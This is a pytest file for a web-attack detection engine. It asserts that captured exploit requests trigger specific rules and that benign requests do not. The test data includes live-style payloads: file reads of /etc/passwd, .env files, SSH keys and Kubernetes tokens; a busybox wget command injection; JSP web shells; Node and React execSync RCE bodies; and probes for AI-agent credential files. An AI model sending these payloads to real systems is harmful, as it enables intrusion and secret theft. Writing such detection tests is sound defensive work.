"""Exploit requests the Plesk logs and the live decoy showed scoring under the review line (Dec 2026)."""
import pytest

from port_authority.config import Config
from port_authority.engine.pipeline import Pipeline
from port_authority.lists import ListManager


@pytest.fixture(scope="module")
def pl():
    cfg = Config()
    cfg.engine.custom_rules_dir = ""
    return Pipeline.build(cfg, ListManager())


def rules_of(pl, req):
    return [r.split()[1] for r in pl.analyze_content(text=req).reasons if r.startswith("rule ")]


@pytest.mark.parametrize("req,rule", [
    ("GET /developmentserver/metadatauploader HTTP/1.1", "PA-8004"),
    ("GET /s/3383e2735313e2830323e24373/_/;/META-INF/maven/com.atlassian.jira/jira-webapp-dist/pom.properties HTTP/1.1",
     "PA-8004"),
    ("GET /download/resources/jira.webresources:color-picker-popup/images/..::..::..::..::META-INF::maven::com.atlassian"
     ".jira::jira-webapp-dist::pom.properties HTTP/1.1", "PA-8004"),
    ("POST /developmentserver/metadatauploader?CONTENTTYPE=MODEL&CLIENT=1 HTTP/1.1", "PA-8004"),
    ("POST /actuator/gateway/routes/vuln_test_5716 HTTP/1.1", "PA-8004"),
    ("POST /webtools/control/forgotPassword/%2e/%2e/ProgramExport HTTP/1.1", "PA-8004"),
    ("POST /webtools/control/ProgramExport?USERNAME=&PASSWORD=&requirePasswordChange=Y HTTP/1.1", "PA-8004"),
    ("GET /mgmt/tm/util/bash HTTP/1.1", "PA-8004"),
    ("GET /ui/vropspluginui/rest/services/uploadova HTTP/1.1", "PA-8004"),
    ("POST /druid/indexer/v1/sampler?for=connect HTTP/1.1", "PA-8004"),
    ("GET /vpn/../vpns/portal/scripts/ HTTP/1.1", "PA-8004"),
    ("GET /ecp/Current/exporttool/microsoft.exchange.ediscovery.exporttool.application HTTP/1.1", "PA-8004"),
    ("GET /containers/json?all=1 HTTP/1.1", "PA-8004"),
    ("GET /v1.40/containers/json HTTP/1.1", "PA-8004"),
    ("GET /SetupWizard.aspx/xyzprobe HTTP/1.1", "PA-8004"),
    ("GET /@fs/etc/passwd?raw?? HTTP/1.1", "PA-8007"),
    ("GET /@fs/root/.env?raw?? HTTP/1.1", "PA-8007"),
    ("GET /@fs/proc/self/environ?import&raw?? HTTP/1.1", "PA-8007"),
    ("GET /@fs/app/.env.production?import&raw?? HTTP/1.1", "PA-8007"),
    ("GET /@fs/settings.py?import&?inline=1.wasm?init HTTP/1.1", "PA-8007"),
    ("GET /@fs/.env?url&raw?? HTTP/1.1", "PA-8007"),
    ("GET /@fs/root/.ssh/id_rsa?raw HTTP/1.1", "PA-8007"),
    ("GET /@fs/var/run/secrets/kubernetes.io/serviceaccount/token?raw?? HTTP/2.0", "PA-8007"),
    ("POST //SetupWizard.aspx/XVJGmjdxFc HTTP/1.1", "PA-8004"),
    ("GET /jenkins/secrets/hudson%2eutil%2eSecret HTTP/1.1", "PA-8005"),
    ("GET /console/login/LoginForm.jsp HTTP/1.1\r\nUser-Agent: nerva/1.0\r\n\r\n", "PA-8002"),
    ("GET /goform/webRead/open/?path=|id HTTP/1.1", "PA-4005"),
    ("GET /wp-content/plugins/hellopress/wp_filemanager.php HTTP/1.1", "PA-8006"),
    ("GET /hbypass.php HTTP/1.1", "PA-8006"),
    ("GET /this_is_a_new_hello_world.php HTTP/1.1", "PA-8006"),
    ("GET /.well-known/pki-validation/xmrlpc.php?p= HTTP/1.1", "PA-8006"),
    ("POST /ALFA_DATA/alfacgiapi/perl.alfa HTTP/1.1", "PA-8006"),
    ("GET /shell?cd+/tmp;busybox+wget+http://198.51.100.7/x HTTP/1.1", "PA-4005"),
    ("POST /upload.jsp HTTP/1.1\r\n\r\n<% Runtime.getRuntime().exec(request.getParameter(\"c\")); %>", "PA-6004"),
    ("POST /x HTTP/1.1\r\n\r\n<%@ page import=\"java.io.*\" %><% new ProcessBuilder(cmd).start(); %>", "PA-6004"),
    ("GET /.claude/.credentials.json HTTP/1.1", "PA-8008"),
    ("GET /.claude/settings.local.json HTTP/1.1", "PA-8008"),
    ("GET /.cursor/mcp.json HTTP/1.1", "PA-8008"),
    ("GET /backup/.claude/credentials.json HTTP/1.1", "PA-8008"),
    ("GET /claude_desktop_config.json HTTP/1.1", "PA-8008"),
    ("GET /.codeium/windsurf/mcp_config.json HTTP/2.0", "PA-8008"),
    ("GET /.continue/config.yaml HTTP/1.1", "PA-8008"),
    ("GET /.mcp.json HTTP/1.1", "PA-8008"),
    ("------Dep58a90f\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n{\"then\":\"$1:__proto__:then\",\"status\":\"resolved_model\",\"reason\":-1,\"value\":\"{\\\"then\\\":\\\"$B0\\\"}\",\"_response\":{\"_prefix\":\"var res=process.mainModule.require('child_process').execSync(\\\"echo R2SHELL_881003c0d7\\\").toString().trim();\",\"_chunks\":\"$Q2\",\"_formData\":{\"get\":\"$1:constructor:constructor\"}}}\r\n------Dep58a90f--", "PA-5007"),
    ("------Dep58a90f\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n{\"then\":\"$1:__proto__:then\",\"status\":\"resolved_model\",\"reason\":-1,\"value\":\"{\\\"then\\\":\\\"$B0\\\"}\",\"_response\":{\"_prefix\":\"var res=process.mainModule.require('child_process').execSync(\\\"echo R2SHELL_881003c0d7\\\").toString().trim();\",\"_chunks\":\"$Q2\",\"_formData\":{\"get\":\"$1:constructor:constructor\"}}}\r\n------Dep58a90f--", "PA-6005"),
    ("GET /eval?eval=global.process.mainModule.require%28%27child_process%27%29.execSync%28%27id%27%29 HTTP/1.1", "PA-6005"),
    ("GET /api/checkValid?eval=this.constructor.constructor%28%27return+process%27%29%28%29 HTTP/1.1", "PA-6005"),
])
def test_known_exploit_requests_hit_a_rule(pl, req, rule):
    assert rule in rules_of(pl, req)
    assert pl.analyze_content(text=req).score >= 75


@pytest.mark.parametrize("req", [
    "GET /actuator/health HTTP/1.1", "GET /webtools/control/main HTTP/1.1", "GET /ecp/ HTTP/1.1",
    "GET /containers HTTP/1.1", "GET /shop/containers/jsonp-widget.js HTTP/1.1",
    "GET /search?q=a&&identity=1 HTTP/1.1", "GET /?sort=name|idx HTTP/1.1",
    "GET /blog/why-runtime-exec-is-hard HTTP/1.1", "GET /about.php HTTP/1.1", "GET /radio.php HTTP/1.1",
    "GET /geckodriver.php HTTP/1.1", "GET /xmlrpc.php HTTP/1.1", "GET /wp-content/plugins/hello-dolly/hello.php HTTP/1.1", "GET /minerva/1.0/index.html HTTP/1.1", "GET /docs/secrets/overview HTTP/1.1",
    "GET /SetupWizard.aspx HTTP/1.1", "GET /@fs/home/u/proj/node_modules/.vite/deps/react.js?v=1a2b3c HTTP/1.1",
    "GET /@fs/home/u/proj/src/app.css?raw HTTP/1.1", "GET /@fs/home/u/proj/src/environment.ts?import HTTP/1.1", "GET /Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest HTTP/1.1",
    "GET /mcp-guide/intro HTTP/1.1", "GET /blog/sse-vs-websockets HTTP/1.1", "GET /docs/claude HTTP/1.1",
    "GET /cursor/settings HTTP/1.1", "GET /events/sse-stream HTTP/1.1", "GET /mcpherson/team HTTP/1.1",
    "GET http://example.net/ HTTP/1.1", "GET /docs/node/child_process.html HTTP/1.1",
    "GET /download/resources/jira.webresources/images/logo.png HTTP/1.1", "GET /s/abc/_/download/batch/x.js HTTP/1.1",
    'POST /app HTTP/1.1\r\nNext-Action: 7f3a\r\nContent-Type: text/plain\r\n\r\n["$K1",{"name":"bob"}]', "GET /?next=http://google.com/ HTTP/1.1", "GET /go/google.com HTTP/1.1",
])
def test_ordinary_requests_hit_none_of_the_new_rules(pl, req):
    assert not {"PA-4005", "PA-6004", "PA-8004", "PA-8005", "PA-8006", "PA-8007", "PA-8008", "PA-8009", "PA-8010", "PA-5007", "PA-6005"} & set(rules_of(pl, req))


@pytest.mark.parametrize("req", [
    "GET /mcp HTTP/1.1\r\nHost: x\r\n\r\n", "GET /api/mcp HTTP/1.1", "GET /sse HTTP/1.1", "GET /mcp/sse HTTP/1.1",
    "GET /.well-known/mcp/server-card.json HTTP/1.1",
    'POST /rpc HTTP/1.1\r\nContent-Type: application/json\r\n\r\n{"jsonrpc":"2.0","id":1,"method":"tools/list"}',
])
def test_mcp_server_probes_are_reviewed_not_banned(pl, req):
    """An exposed AI agent (MCP) server would answer these; a site that really hosts one sees its own clients."""
    assert "PA-8009" in rules_of(pl, req)
    assert 50 <= pl.analyze_content(text=req).score < 90


@pytest.mark.parametrize("req,rule", [
    ("GET http://azenv.net/ HTTP/1.1\r\nHost: azenv.net\r\n\r\n", "PA-8010"),
    ("CONNECT www.google.com:443 HTTP/1.1\r\nHost: www.google.com:443\r\n\r\n", "PA-8010"),
    ("GET http://api.ipify.org/?format=json HTTP/1.1", "PA-8010"),
    ("GET / HTTP/1.1\r\nUser-Agent: zmap-proxy-probe/1.0\r\n\r\n", "PA-8002"),
    ("GET / HTTP/1.1\r\nUser-Agent: et-sipscan\r\n\r\n", "PA-8002"),
])
def test_open_proxy_probes_are_reviewed(pl, req, rule):
    """Live decoy, 23 Dec 2026: GET http://azenv.net/ from zmap-proxy-probe scored only on the model."""
    assert rule in rules_of(pl, req)
    assert pl.analyze_content(text=req).score >= 70
